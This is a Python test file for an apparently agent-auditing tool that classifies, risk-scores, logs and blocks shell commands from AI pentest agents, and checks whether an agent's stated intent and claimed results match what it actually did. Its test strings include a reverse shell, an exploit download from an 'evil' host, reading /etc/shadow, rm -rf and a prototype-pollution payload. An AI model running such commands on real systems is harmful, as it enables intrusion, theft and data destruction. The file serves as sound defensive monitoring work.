"""Tests for classification, gating, audit integrity, and visual exports.

Run with:  python3 -m pytest   (or)   python3 -m unittest discover tests
"""

from __future__ import annotations

import json
import unittest
from pathlib import Path
from tempfile import TemporaryDirectory

from glassbox.classifier import classify, parse, score_risk
from glassbox.faithfulness import check_faithfulness
from glassbox.loop import Action, Observation, SimulatedExecutor, run_agent
from glassbox.recorder import GlassBoxRecorder, deny_gate, load_records
from glassbox.schema import CommandRecord
from glassbox.viz.navigator import build_navigator_layer
from glassbox.viz.timeline import render_timeline


class TestClassifier(unittest.TestCase):
    def test_parse_extracts_tool_target_flags(self):
        p = parse("nmap -sV -p- 10.0.0.5")
        self.assertEqual(p.tool, "nmap")
        self.assertEqual(p.target, "10.0.0.5")
        self.assertIn("-sV", p.flags)

    def test_parse_handles_path_prefixed_tool(self):
        self.assertEqual(parse("/usr/bin/sqlmap -u http://x.test").tool, "sqlmap")

    def test_parse_url_target(self):
        self.assertEqual(parse("nikto -h http://example.com").target, "http://example.com")

    def test_compound_command_finds_real_tool(self):
        # echo wrapper must not hide the curl recon call
        rec = classify('echo "=== headers ===" && curl -s -I http://testphp.vulnweb.com/ | head -30')
        self.assertEqual(rec.parsed.tool, "curl")
        self.assertEqual(rec.phase, "Reconnaissance")
        self.assertEqual(rec.mitre.technique, "T1592")

    def test_prefers_mapped_tool_across_segments(self):
        rec = classify("cd /tmp && nmap -sV scanme.nmap.org")
        self.assertEqual(rec.parsed.tool, "nmap")
        self.assertEqual(rec.mitre.technique, "T1046")

    def test_sees_through_sudo_and_env(self):
        self.assertEqual(parse("sudo nmap -sS 10.0.0.1").tool, "nmap")
        self.assertEqual(parse("DEBUG=1 sqlmap -u http://x.test").tool, "sqlmap")

    def test_sees_through_bash_dash_c(self):
        self.assertEqual(parse('bash -c "nikto -h http://x.test"').tool, "nikto")

    def test_malformed_quotes_do_not_raise(self):
        # Unbalanced quote must fall back, not crash.
        self.assertTrue(parse('curl "http://x.test').tool == "curl")

    def test_known_tool_maps_to_mitre_and_phase(self):
        rec = classify("nmap -sV 10.0.0.5")
        self.assertEqual(rec.phase, "Reconnaissance")
        self.assertEqual(rec.mitre.technique, "T1046")
        self.assertEqual(rec.risk, "low")

    def test_unknown_tool_falls_back(self):
        rec = classify("quux --do-thing")
        self.assertEqual(rec.phase, "Unknown")
        self.assertIsNone(rec.mitre)
        self.assertEqual(rec.risk, "medium")

    def test_attack_shape_overrides_tool_phase(self):
        # curl is a recon tool, but a __proto__ payload makes it Exploitation
        rec = classify('curl -X POST http://t/p -d \'{"__proto__":{"isAdmin":true}}\'')
        self.assertEqual(rec.phase, "Exploitation")
        self.assertEqual(rec.mitre.technique, "T1190")

    def test_phase_pattern_coverage(self):
        cases = {
            "nmap -sV t": "Reconnaissance",
            "msfvenom -p linux/x64/shell -f elf": "Weaponization",
            "wget http://evil/exploit.py -O /tmp/x": "Delivery",
            "sqlmap -u http://t/p?id=1 --dump": "Actions on Objectives",
            "echo '<?php ?>' > /var/www/shell.php": "Installation",
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1": "Command and Control",
            "cat /etc/shadow": "Actions on Objectives",
        }
        for cmd, phase in cases.items():
            self.assertEqual(classify(cmd).phase, phase, cmd)

    def test_destructive_override(self):
        self.assertEqual(score_risk("rm -rf /var/log", "low"), "destructive")
        self.assertEqual(classify("rm -rf /").risk, "destructive")


class TestRecorderGate(unittest.TestCase):
    def test_destructive_blocked_by_default_gate(self):
        with TemporaryDirectory() as d:
            rec = GlassBoxRecorder(Path(d) / "a.jsonl", approval_gate=deny_gate)
            r = rec.submit("rm -rf /data", intent="cleanup")
            self.assertEqual(r.approval, "blocked")
            self.assertEqual(r.status, "blocked")

    def test_low_risk_auto_approved(self):
        with TemporaryDirectory() as d:
            rec = GlassBoxRecorder(Path(d) / "a.jsonl")
            r = rec.submit("nmap 10.0.0.5")
            self.assertEqual(r.approval, "auto")

    def test_approved_when_gate_allows(self):
        with TemporaryDirectory() as d:
            rec = GlassBoxRecorder(Path(d) / "a.jsonl", approval_gate=lambda _r: True)
            r = rec.submit("rm -rf /tmp/x")
            self.assertEqual(r.approval, "human_approved")

    def test_audit_log_hash_chain_intact(self):
        with TemporaryDirectory() as d:
            rec = GlassBoxRecorder(Path(d) / "a.jsonl")
            r = rec.submit("nmap 10.0.0.5")
            rec.complete(r, status="success", result_summary="ok")
            self.assertTrue(rec.verify_log())

    def test_chain_survives_recorder_restart(self):
        with TemporaryDirectory() as d:
            path = Path(d) / "a.jsonl"
            r1 = GlassBoxRecorder(path)
            r1.complete(r1.submit("nmap 10.0.0.1"), status="success")
            r2 = GlassBoxRecorder(path)  # restart: must resume the chain
            r2.complete(r2.submit("nmap 10.0.0.2"), status="success")
            self.assertTrue(r2.verify_log())
            self.assertEqual(len(load_records(path)), 2)

    def test_tampering_breaks_chain(self):
        with TemporaryDirectory() as d:
            path = Path(d) / "a.jsonl"
            rec = GlassBoxRecorder(path)
            r = rec.submit("nmap 10.0.0.5")
            rec.complete(r, status="success", result_summary="ok")
            lines = path.read_text().splitlines()
            obj = json.loads(lines[0])
            obj["record"]["command"] = "nmap 10.0.0.6"  # silent edit
            lines[0] = json.dumps(obj)
            path.write_text("\n".join(lines) + "\n")
            self.assertFalse(rec.verify_log())


class TestLoop(unittest.TestCase):
    def _plan(self):
        plan = [
            Action("nmap -sV 10.0.0.5", "recon"),
            Action("rm -rf /var/log", "cover tracks"),
        ]
        return lambda hist: plan[len(hist)] if len(hist) < len(plan) else None

    def test_loop_runs_and_blocks_destructive(self):
        with TemporaryDirectory() as d:
            rec = GlassBoxRecorder(Path(d) / "a.jsonl")
            records = run_agent(self._plan(), rec, executor=SimulatedExecutor())
            self.assertEqual(len(records), 2)
            self.assertEqual(records[0].status, "success")
            self.assertEqual(records[1].approval, "blocked")

    def test_blocked_command_not_executed(self):
        with TemporaryDirectory() as d:
            rec = GlassBoxRecorder(Path(d) / "a.jsonl")
            ran: list[str] = []

            def spy(record):
                ran.append(record.command)
                return "success", "ran", []

            run_agent(self._plan(), rec, executor=spy)
            self.assertIn("nmap -sV 10.0.0.5", ran)
            self.assertNotIn("rm -rf /var/log", ran)


class TestReconstruction(unittest.TestCase):
    def test_roundtrip_from_dict(self):
        rec = classify("nmap -sV 10.0.0.5", intent="recon")
        back = CommandRecord.from_dict(rec.to_dict())
        self.assertEqual(back.command, rec.command)
        self.assertEqual(back.mitre.technique, "T1046")
        self.assertEqual(back.parsed.target, "10.0.0.5")

    def test_load_records_keeps_final_state(self):
        with TemporaryDirectory() as d:
            path = Path(d) / "a.jsonl"
            rec = GlassBoxRecorder(path)
            r = rec.submit("nmap 10.0.0.5")
            rec.complete(r, status="success", result_summary="3 ports")
            loaded = load_records(path)
            self.assertEqual(len(loaded), 1)
            self.assertEqual(loaded[0].status, "success")      # completed, not pending
            self.assertEqual(loaded[0].result_summary, "3 ports")


class TestFaithfulness(unittest.TestCase):
    def test_honest_recon_is_consistent(self):
        rec = classify("nmap -sV 10.0.0.5", intent="map open services on the host")
        self.assertEqual(rec.faithfulness.verdict, "consistent")

    def test_passive_wording_for_aggressive_action_is_suspicious(self):
        rec = classify("hydra -l admin -P rockyou.txt ssh://10.0.0.5",
                       intent="just checking which services respond")
        self.assertEqual(rec.faithfulness.verdict, "suspicious")
        self.assertTrue(rec.faithfulness.reasons)

    def test_honest_aggressive_intent_not_flagged(self):
        # Admitting the brute-force suppresses the passive-vs-aggressive flag.
        rec = classify("hydra -l admin -P rockyou.txt ssh://10.0.0.5",
                       intent="brute-force the SSH login")
        self.assertEqual(rec.faithfulness.verdict, "consistent")

    def test_target_mismatch_flagged(self):
        rec = classify("nmap -sV 10.0.0.9", intent="scan 10.0.0.5 for open ports")
        self.assertEqual(rec.faithfulness.verdict, "suspicious")

    def test_high_risk_without_intent_is_unverified(self):
        res = check_faithfulness(classify("sqlmap -u http://x.test --batch"))
        self.assertEqual(res.verdict, "unverified")

    def test_faithfulness_survives_log_roundtrip(self):
        rec = classify("hydra ssh://10.0.0.5", intent="just checking")
        back = CommandRecord.from_dict(rec.to_dict())
        self.assertEqual(back.faithfulness.verdict, rec.faithfulness.verdict)


class TestClaudeCodeHook(unittest.TestCase):
    def _prompt_event(self, text, cwd="/proj"):
        return {"hook_event_name": "UserPromptSubmit", "prompt": text, "cwd": cwd}

    def _bash_event(self, command, description="", cwd="/proj"):
        return {
            "hook_event_name": "PreToolUse",
            "tool_name": "Bash",
            "tool_input": {"command": command, "description": description},
            "cwd": cwd,
        }

    def test_prompt_then_command_links_prompt(self):
        from glassbox.integrations.claude_code import handle_event
        with TemporaryDirectory() as d:
            log = Path(d) / "audit.jsonl"
            handle_event(self._prompt_event("scan the lab box"), log_path=log)
            out = handle_event(self._bash_event("nmap -sV 10.0.0.5", "recon"), log_path=log)
            self.assertIsNone(out)  # low risk -> silent allow
            recs = load_records(log)
            self.assertEqual(len(recs), 1)
            self.assertEqual(recs[0].prompt, "scan the lab box")
            self.assertEqual(recs[0].intent, "recon")
            self.assertEqual(recs[0].agent, "claude-code")

    def test_destructive_command_denied(self):
        from glassbox.integrations.claude_code import handle_event
        with TemporaryDirectory() as d:
            log = Path(d) / "audit.jsonl"
            out = handle_event(self._bash_event("rm -rf /var/log", "cleanup"), log_path=log)
            self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "deny")
            self.assertEqual(load_records(log)[0].approval, "blocked")

    def test_suspicious_command_allowed_with_context(self):
        from glassbox.integrations.claude_code import handle_event
        with TemporaryDirectory() as d:
            log = Path(d) / "audit.jsonl"
            out = handle_event(
                self._bash_event("hydra -l admin -P rockyou.txt ssh://10.0.0.5",
                                 "just checking services"),
                log_path=log,
            )
            self.assertIn("additionalContext", out["hookSpecificOutput"])
            self.assertNotIn("permissionDecision", out["hookSpecificOutput"])

    def test_posttooluse_captures_output(self):
        from glassbox.integrations.claude_code import handle_event
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            handle_event({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                          "session_id": "s", "tool_use_id": "t1", "cwd": "/p",
                          "tool_input": {"command": "nmap 10.0.0.5", "description": "scan"}},
                         log_path=log)
            handle_event({"hook_event_name": "PostToolUse", "tool_name": "Bash",
                          "session_id": "s", "tool_use_id": "t1", "cwd": "/p",
                          "tool_response": {"stdout": "80/tcp open http\ndone",
                                            "stderr": "", "returnCode": 0}},
                         log_path=log)
            rec = load_records(log)[0]
            self.assertEqual(rec.status, "success")
            self.assertEqual(rec.exit_code, 0)
            self.assertIn("open http", rec.output)
            self.assertEqual(rec.result_summary, "done")

    def test_posttooluse_nonzero_is_failure(self):
        from glassbox.integrations.claude_code import handle_event
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            handle_event({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                          "session_id": "s", "tool_use_id": "t2",
                          "tool_input": {"command": "curl http://x.test"}}, log_path=log)
            handle_event({"hook_event_name": "PostToolUse", "tool_name": "Bash",
                          "session_id": "s", "tool_use_id": "t2",
                          "tool_response": {"stdout": "", "stderr": "connection refused",
                                            "returnCode": 7}}, log_path=log)
            rec = load_records(log)[0]
            self.assertEqual(rec.status, "failure")
            self.assertIn("connection refused", rec.output)

    def test_reasoning_extracted_from_transcript(self):
        from glassbox.integrations.claude_code import _reasoning_for
        with TemporaryDirectory() as d:
            tr = Path(d) / "t.jsonl"
            tr.write_text("\n".join([
                json.dumps({"type": "user", "message": {"role": "user", "content": "scan it"}}),
                json.dumps({"type": "assistant", "message": {"role": "assistant",
                    "content": [{"type": "text", "text": "Let me start with a service scan."}]}}),
                json.dumps({"type": "assistant", "message": {"role": "assistant",
                    "content": [{"type": "tool_use", "id": "tu1", "name": "Bash",
                                 "input": {"command": "nmap x"}}]}}),
            ]) + "\n")
            self.assertEqual(_reasoning_for(str(tr), "tu1"),
                             "Let me start with a service scan.")

    def test_reasoning_resets_after_tool_result(self):
        from glassbox.integrations.claude_code import _reasoning_for
        with TemporaryDirectory() as d:
            tr = Path(d) / "t.jsonl"
            tr.write_text("\n".join([
                json.dumps({"message": {"role": "assistant",
                    "content": [{"type": "text", "text": "first thought"}]}}),
                json.dumps({"message": {"role": "assistant",
                    "content": [{"type": "tool_use", "id": "a", "name": "Bash", "input": {}}]}}),
                json.dumps({"message": {"role": "user",
                    "content": [{"type": "tool_result", "content": "ok"}]}}),
                json.dumps({"message": {"role": "assistant",
                    "content": [{"type": "text", "text": "second thought"}]}}),
                json.dumps({"message": {"role": "assistant",
                    "content": [{"type": "tool_use", "id": "b", "name": "Bash", "input": {}}]}}),
            ]) + "\n")
            self.assertEqual(_reasoning_for(str(tr), "a"), "first thought")
            self.assertEqual(_reasoning_for(str(tr), "b"), "second thought")  # not "first"

    def test_mine_turn_reasoning_thinking_conclusion(self):
        from glassbox.integrations.claude_code import _mine_turn
        with TemporaryDirectory() as d:
            tr = Path(d) / "t.jsonl"
            tr.write_text("\n".join([
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "thinking", "thinking": "port 80 is likely the app"}]}}),
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "text", "text": "Let me scan services."}]}}),
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "tool_use", "id": "a", "name": "Bash", "input": {}}]}}),
                json.dumps({"message": {"role": "user", "content": [
                    {"type": "tool_result", "content": "80/tcp open"}]}}),
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "text", "text": "Web app confirmed; test SQLi next."}]}}),
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "tool_use", "id": "b", "name": "Bash", "input": {}}]}}),
            ]) + "\n")
            m = _mine_turn(str(tr))
            self.assertEqual(m["a"]["thinking"], "port 80 is likely the app")
            self.assertEqual(m["a"]["reasoning"], "Let me scan services.")
            self.assertEqual(m["a"]["conclusion"], "Web app confirmed; test SQLi next.")
            # that same text is the reasoning that motivated command b
            self.assertEqual(m["b"]["reasoning"], "Web app confirmed; test SQLi next.")

    def test_parse_mirror_markers(self):
        from glassbox.integrations.claude_code import _parse_markers
        mk = _parse_markers(
            "found it.\n[MIRROR] evidence=quote errors hypothesis=SQLi why=length flips\n\nok")
        self.assertEqual(len(mk), 1)
        self.assertEqual(mk[0]["hypothesis"], "SQLi")
        self.assertEqual(mk[0]["evidence"], "quote errors")

    def test_stop_hook_records_narrative_and_backfills(self):
        from glassbox.integrations.claude_code import handle_event
        from glassbox.dashboard import build_payload
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            tr = Path(d) / "t.jsonl"
            tr.write_text("\n".join([
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "text", "text": "scanning now"}]}}),
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "tool_use", "id": "tu", "name": "Bash", "input": {}}]}}),
                json.dumps({"message": {"role": "user", "content": [
                    {"type": "tool_result", "content": "open"}]}}),
                json.dumps({"message": {"role": "assistant", "content": [
                    {"type": "text", "text": "found it open"}]}}),
            ]) + "\n")
            handle_event({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                          "session_id": "s", "tool_use_id": "tu",
                          "tool_input": {"command": "nmap x"}}, log_path=log)
            handle_event({"hook_event_name": "Stop", "session_id": "s",
                          "transcript_path": str(tr),
                          "last_assistant_message": "I scanned and found it open."},
                         log_path=log)
            rec = load_records(log)[0]
            self.assertEqual(rec.conclusion, "found it open")
            self.assertEqual(build_payload(log)["narratives"]["s"],
                             "I scanned and found it open.")

    def test_reasoning_missing_transcript_safe(self):
        from glassbox.integrations.claude_code import _reasoning_for
        self.assertEqual(_reasoning_for("/no/such/file.jsonl", "x"), "")
        self.assertEqual(_reasoning_for("", ""), "")

    def test_posttooluse_string_response(self):
        from glassbox.integrations.claude_code import _parse_bash_response
        status, summary, output, code = _parse_bash_response("just a string result")
        self.assertEqual(status, "success")
        self.assertIn("just a string", output)

    def test_non_bash_tool_ignored(self):
        from glassbox.integrations.claude_code import handle_event
        with TemporaryDirectory() as d:
            log = Path(d) / "audit.jsonl"
            evt = {"hook_event_name": "PreToolUse", "tool_name": "Edit",
                   "tool_input": {"file_path": "x"}, "cwd": d}
            self.assertIsNone(handle_event(evt, log_path=log))
            self.assertEqual(load_records(log), [])


class TestDashboard(unittest.TestCase):
    def test_hook_captures_session_id(self):
        from glassbox.integrations.claude_code import handle_event
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            handle_event({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                          "session_id": "sess-123", "cwd": "/proj",
                          "tool_input": {"command": "nmap 10.0.0.5", "description": "recon"}},
                         log_path=log)
            self.assertEqual(load_records(log)[0].session, "sess-123")

    def test_payload_groups_sessions(self):
        from glassbox.dashboard import build_payload
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            a = GlassBoxRecorder(log)
            a.record_prompt("do recon", session="sess-A")
            a.complete(a.submit("nmap 10.0.0.1", session="sess-A"), status="success")
            a.submit("rm -rf /etc", session="sess-B")  # destructive -> blocked
            payload = build_payload(log)
            self.assertEqual(payload["summary"]["sessions"], 2)
            self.assertEqual(payload["summary"]["active_sessions"], 2)  # just written
            by_id = {s["id"]: s for s in payload["sessions"]}
            self.assertEqual(by_id["sess-B"]["blocked"], 1)
            self.assertEqual(by_id["sess-A"]["commands"], 1)

    def test_hook_captures_todo_plan(self):
        from glassbox.integrations.claude_code import handle_event
        from glassbox.dashboard import build_payload
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            todos = [{"content": "Recon the host", "status": "completed"},
                     {"content": "Exploit SQLi", "status": "pending"}]
            out = handle_event({"hook_event_name": "PreToolUse", "tool_name": "TodoWrite",
                                "session_id": "s1", "cwd": "/p",
                                "tool_input": {"todos": todos}}, log_path=log)
            self.assertIsNone(out)  # plan capture never blocks
            payload = build_payload(log)
            self.assertIn("s1", payload["plans"])
            self.assertEqual(payload["plans"]["s1"][1]["content"], "Exploit SQLi")
            self.assertEqual(load_records(log), [])  # a plan is not a command

    def test_record_plan_event(self):
        from glassbox.dashboard import build_payload
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            GlassBoxRecorder(log).record_plan(
                [{"content": "scan", "status": "in_progress"}], session="s2")
            self.assertEqual(build_payload(log)["plans"]["s2"][0]["status"], "in_progress")

    def test_connect_info_has_hook_and_settings(self):
        from glassbox.dashboard import connect_info
        info = connect_info("/tmp/x/audit.jsonl")
        self.assertTrue(info["hook_path"].endswith("integrations/claude_code.py"))
        self.assertIn("UserPromptSubmit", info["settings_json"])
        self.assertIn("PreToolUse", info["settings_json"])
        self.assertIn("GLASSBOX_LOG", info["env_line"])


class TestConnect(unittest.TestCase):
    def test_scaffold_writes_hook_settings(self):
        from glassbox.connect import scaffold, hook_path
        with TemporaryDirectory() as d:
            info = scaffold(d)
            settings = json.loads((Path(d) / ".claude" / "settings.json").read_text())
            pre = settings["hooks"]["PreToolUse"][0]
            self.assertEqual(pre["matcher"], "Bash|TodoWrite")
            self.assertEqual(pre["hooks"][0]["args"], [hook_path()])
            self.assertIn("UserPromptSubmit", settings["hooks"])
            self.assertFalse(info["needs_env"])  # default local log

    def test_scaffold_merges_existing_settings(self):
        from glassbox.connect import scaffold
        with TemporaryDirectory() as d:
            cdir = Path(d) / ".claude"
            cdir.mkdir()
            (cdir / "settings.json").write_text('{"permissions":{"allow":["WebSearch"]}}')
            scaffold(d)
            settings = json.loads((cdir / "settings.json").read_text())
            self.assertEqual(settings["permissions"]["allow"], ["WebSearch"])  # preserved
            self.assertIn("PreToolUse", settings["hooks"])                     # added

    def test_scaffold_custom_log_needs_env(self):
        from glassbox.connect import scaffold
        with TemporaryDirectory() as d:
            info = scaffold(d, log_path=str(Path(d) / "shared.jsonl"))
            self.assertTrue(info["needs_env"])
            self.assertTrue(info["log_path"].endswith("shared.jsonl"))


class TestViz(unittest.TestCase):
    def test_navigator_layer_counts_techniques(self):
        recs = [classify("nmap 10.0.0.1"), classify("nmap 10.0.0.2"), classify("sqlmap -u http://x.test")]
        layer = build_navigator_layer(recs)
        by_id = {t["techniqueID"]: t["score"] for t in layer["techniques"]}
        self.assertEqual(by_id["T1046"], 2)
        self.assertEqual(by_id["T1190"], 1)

    def test_timeline_escapes_untrusted_output(self):
        rec = classify("nmap 10.0.0.5", intent="<script>alert(1)</script>")
        html = render_timeline([rec])
        self.assertNotIn("<script>alert(1)</script>", html)
        self.assertIn("&lt;script&gt;", html)


class TestAgentDeclaredPhase(unittest.TestCase):
    def test_resolve_phase_synonyms(self):
        from glassbox.classifier import resolve_phase
        self.assertEqual(resolve_phase("exploit"), "Exploitation")
        self.assertEqual(resolve_phase("C2"), "Command and Control")
        self.assertEqual(resolve_phase("exfil"), "Actions on Objectives")
        self.assertEqual(resolve_phase("Reconnaissance"), "Reconnaissance")
        self.assertEqual(resolve_phase("nonsense"), "")

    def test_agent_phase_overrides_classifier(self):
        # a bare curl would classify as Recon; the agent declares Exploitation
        rec = classify("curl http://t/", phase="exploit")
        self.assertEqual(rec.phase, "Exploitation")
        self.assertEqual(rec.phase_source, "agent")

    def test_unknown_phase_falls_back_to_heuristic(self):
        rec = classify("nmap -sV 10.0.0.5", phase="banana")
        self.assertEqual(rec.phase, "Reconnaissance")
        self.assertEqual(rec.phase_source, "glassbox")

    def test_mcp_run_command_uses_declared_phase(self):
        from glassbox.mcp import MCPContext, handle_jsonrpc
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            ctx = MCPContext(recorder=GlassBoxRecorder(log))
            handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                            "params": {"name": "run_command",
                                       "arguments": {"command": "curl http://10.0.0.5/admin",
                                                     "phase": "Exploitation",
                                                     "reasoning": "render the SSTI sink"}}}, ctx)
            [rec] = load_records(log)
            self.assertEqual(rec.phase, "Exploitation")
            self.assertEqual(rec.phase_source, "agent")
            self.assertEqual(rec.reasoning, "render the SSTI sink")

    def test_hook_splits_phase_and_captures_thinking(self):
        from glassbox.integrations.claude_code import _split_phase
        phase, rest = _split_phase("Exploitation: pollute the prototype")
        self.assertEqual(phase, "Exploitation")
        self.assertEqual(rest, "pollute the prototype")
        self.assertEqual(_split_phase("just a plain description"), ("", "just a plain description"))


class TestTargets(unittest.TestCase):
    def test_normalize_strips_scheme_port_path(self):
        from glassbox.targets import normalize_target
        self.assertEqual(normalize_target("https://user@10.0.0.5:3000/admin?x=1"), "10.0.0.5")
        self.assertEqual(normalize_target("http://Example.COM/path"), "example.com")
        self.assertEqual(normalize_target(""), "")

    def test_classify_types(self):
        from glassbox.targets import classify_target
        self.assertEqual(classify_target("http://127.0.0.1:3000/admin"), "loopback")
        self.assertEqual(classify_target("https://shop.example.com"), "web")
        self.assertEqual(classify_target("10.0.0.5"), "ipv4")
        self.assertEqual(classify_target("10.0.0.0/24"), "cidr")
        self.assertEqual(classify_target("example.com"), "host")

    def test_build_targets_aggregates_and_sorts_by_severity(self):
        from glassbox.targets import build_targets
        a = classify("nmap -sV 10.0.0.5")
        b = classify("curl http://shop.example.com/")
        b.findings = [{"type": "vuln", "label": "x", "severity": "critical", "insight": ""}]
        b.status = "success"
        c = classify("nmap -sV 10.0.0.5")  # same host as a
        targets = build_targets([a, b, c])
        hosts = [t["host"] for t in targets]
        self.assertEqual(hosts[0], "shop.example.com")  # critical finding -> first
        self.assertIn("10.0.0.5", hosts)
        tip = next(t for t in targets if t["host"] == "10.0.0.5")
        self.assertEqual(tip["commands"], 2)  # two commands against the same host
        self.assertEqual(tip["type"], "ipv4")

    def test_payload_exposes_targets_and_tags_records(self):
        from glassbox.dashboard import build_payload
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            rec = GlassBoxRecorder(log)
            r = rec.submit("curl http://127.0.0.1:3000/admin")
            rec.complete(r, status="success", result_summary="ok")
            payload = build_payload(log)
            self.assertGreaterEqual(payload["summary"]["targets"], 1)
            self.assertEqual(payload["targets"][0]["host"], "127.0.0.1")
            self.assertEqual(payload["records"][0]["target_host"], "127.0.0.1")
            self.assertEqual(payload["records"][0]["target_type"], "loopback")


class TestSarifExport(unittest.TestCase):
    def _rec_with_findings(self):
        rec = classify("sqlmap -u https://shop.example.com/item?id=1", phase="Exploitation")
        rec.findings = [
            {"type": "vuln", "label": "SQL injection confirmed", "severity": "critical",
             "insight": "sqlmap CONFIRMED SQL injection"},
            {"type": "port", "label": "80/tcp http", "severity": "info", "insight": "open port"},
        ]
        return rec

    def test_sarif_structure_and_level_mapping(self):
        from glassbox.export_sarif import build_sarif
        sarif = build_sarif([self._rec_with_findings()])
        self.assertEqual(sarif["version"], "2.1.0")
        run = sarif["runs"][0]
        self.assertEqual(run["tool"]["driver"]["name"], "GlassBox")
        results = run["results"]
        self.assertEqual(len(results), 2)
        crit = next(r for r in results if "SQL" in r["message"]["text"])
        self.assertEqual(crit["level"], "error")           # critical -> error
        info = next(r for r in results if r["ruleId"].startswith("port"))
        self.assertEqual(info["level"], "note")            # info -> note

    def test_sarif_location_and_mitre(self):
        from glassbox.export_sarif import build_sarif
        crit = build_sarif([self._rec_with_findings()])["runs"][0]["results"][0]
        loc = crit["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        self.assertIn("shop.example.com", loc)
        self.assertIn("T1190", crit["properties"].get("tags", []))
        self.assertEqual(crit["properties"]["phase"], "Exploitation")

    def test_sarif_rules_deduped(self):
        from glassbox.export_sarif import build_sarif
        rules = build_sarif([self._rec_with_findings()])["runs"][0]["tool"]["driver"]["rules"]
        ids = [r["id"] for r in rules]
        self.assertEqual(len(ids), len(set(ids)))          # unique
        self.assertTrue(any(i.startswith("vuln/") for i in ids))

    def test_report_cli_writes_sarif(self):
        from glassbox.__main__ import main
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            rec = GlassBoxRecorder(log)
            r = rec.submit("sqlmap -u http://x.test?id=1")
            rec.complete(r, status="success", result_summary="is vulnerable\nback-end DBMS: MySQL")
            out = Path(d) / "report"
            rc = main(["report", str(log), "--out", str(out), "--sarif"])
            self.assertEqual(rc, 0)
            sarif = json.loads((out / "findings.sarif.json").read_text())
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertGreaterEqual(len(sarif["runs"][0]["results"]), 1)


class TestHallucinationCheck(unittest.TestCase):
    def _rec(self, conclusion="", output="", status="success", exit_code=0, findings=None):
        r = classify("curl http://10.0.0.5/admin")
        r.conclusion = conclusion
        r.output = output
        r.status = status
        r.exit_code = exit_code
        r.findings = findings or []
        return r

    def test_no_conclusion_is_consistent(self):
        from glassbox.faithfulness import check_output_faithfulness
        self.assertEqual(check_output_faithfulness(self._rec()).verdict, "consistent")

    def test_claim_with_supporting_finding_is_consistent(self):
        from glassbox.faithfulness import check_output_faithfulness
        r = self._rec(conclusion="confirmed SQL injection on the login form",
                      output="Parameter: id is vulnerable",
                      findings=[{"type": "vuln", "label": "SQLi", "severity": "critical", "insight": ""}])
        self.assertEqual(check_output_faithfulness(r).verdict, "consistent")

    def test_claim_but_command_failed_is_suspicious(self):
        from glassbox.faithfulness import check_output_faithfulness
        r = self._rec(conclusion="got root on the host", output="curl: (7) Connection refused",
                      status="failure", exit_code=7)
        res = check_output_faithfulness(r)
        self.assertEqual(res.verdict, "suspicious")
        self.assertTrue(res.reasons)

    def test_claim_unbacked_by_output_is_suspicious(self):
        from glassbox.faithfulness import check_output_faithfulness
        # claims admin access but the output shows an ordinary page, no finding
        r = self._rec(conclusion="successfully bypassed auth and got admin access",
                      output="<html><body>Please log in</body></html>")
        self.assertEqual(check_output_faithfulness(r).verdict, "suspicious")

    def test_claim_literally_in_output_is_consistent(self):
        from glassbox.faithfulness import check_output_faithfulness
        r = self._rec(conclusion="the response confirmed it is vulnerable",
                      output="the parameter is vulnerable to injection")
        self.assertEqual(check_output_faithfulness(r).verdict, "consistent")

    def test_recorder_annotate_runs_hallucination_check(self):
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            rec = GlassBoxRecorder(log)
            rec.submit("curl http://10.0.0.5/admin", tool_use_id="tu1")
            rec.complete_by_tool_use_id("tu1", status="failure",
                                        output="curl: (7) Connection refused", exit_code=7)
            rec.annotate_by_tool_use_id("tu1", conclusion="got root, full compromise achieved")
            [r] = load_records(log)
            self.assertIsNotNone(r.output_faithfulness)
            self.assertEqual(r.output_faithfulness.verdict, "suspicious")


class TestInterpreter(unittest.TestCase):
    def test_nmap_output_yields_open_ports(self):
        from glassbox.interpreter import interpret
        out = "22/tcp open ssh OpenSSH 8.2\n80/tcp open http nginx 1.18\n443/tcp closed https"
        findings = interpret("nmap", "nmap -sV 10.0.0.5", out)
        ports = {f["label"] for f in findings if f["type"] == "port"}
        self.assertIn("22/tcp ssh", ports)
        self.assertIn("80/tcp http", ports)
        self.assertEqual(len(ports), 2)  # the closed port is not a finding

    def test_sqlmap_confirms_critical_vuln(self):
        from glassbox.interpreter import interpret, worst_severity
        out = "Parameter: id (GET)\n  Type: boolean-based blind\nis vulnerable\nback-end DBMS: MySQL"
        findings = interpret("sqlmap", "sqlmap -u http://x.test?id=1", out)
        self.assertTrue(any(f["type"] == "vuln" for f in findings))
        self.assertEqual(worst_severity(findings), "critical")

    def test_generic_detectors_catch_secret_and_rce(self):
        from glassbox.interpreter import interpret
        secret = interpret("cat", "cat config.php", "DB_PASS = 'sup3rs3cret'")
        self.assertTrue(any(f["type"] == "secret" for f in secret))
        rce = interpret("curl", "curl http://x/admin", "uid=0(root) gid=0(root) groups=0(root)")
        self.assertTrue(any(f["type"] == "vuln" and f["severity"] == "critical" for f in rce))

    def test_empty_output_is_safe(self):
        from glassbox.interpreter import interpret
        self.assertEqual(interpret("nmap", "nmap x", ""), [])
